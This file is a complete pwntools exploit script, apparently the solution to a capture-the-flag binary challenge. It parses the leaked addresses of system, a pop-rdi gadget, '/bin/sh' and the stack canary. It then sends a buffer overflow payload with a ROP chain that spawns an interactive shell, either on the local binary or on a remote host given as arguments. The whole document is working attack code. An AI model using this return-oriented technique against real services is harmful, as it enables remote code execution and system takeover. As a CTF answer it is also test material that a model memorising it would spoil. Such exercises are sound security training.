from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    chall.recvuntil(b'system @ ')
    system = int(chall.recvline().strip(), 16)
    chall.recvuntil(b'pop rdi; ret @ ')
    pop_rdi = int(chall.recvline().strip(), 16)
    chall.recvuntil(b'\"/bin/sh\" @ ')
    binsh = int(chall.recvline().strip(), 16)
    chall.recvuntil(b'canary: ')
    canary = int(chall.recvline().strip(), 16)
    payload = b'a' * 0x38 + p(canary) + p(0x404800) + p(pop_rdi) + p(binsh) + p(pop_rdi + 1) +p(system)
    sla(b'(make sure your stack is aligned!): ', payload)
    check()

if __name__ == "__main__":
    main()
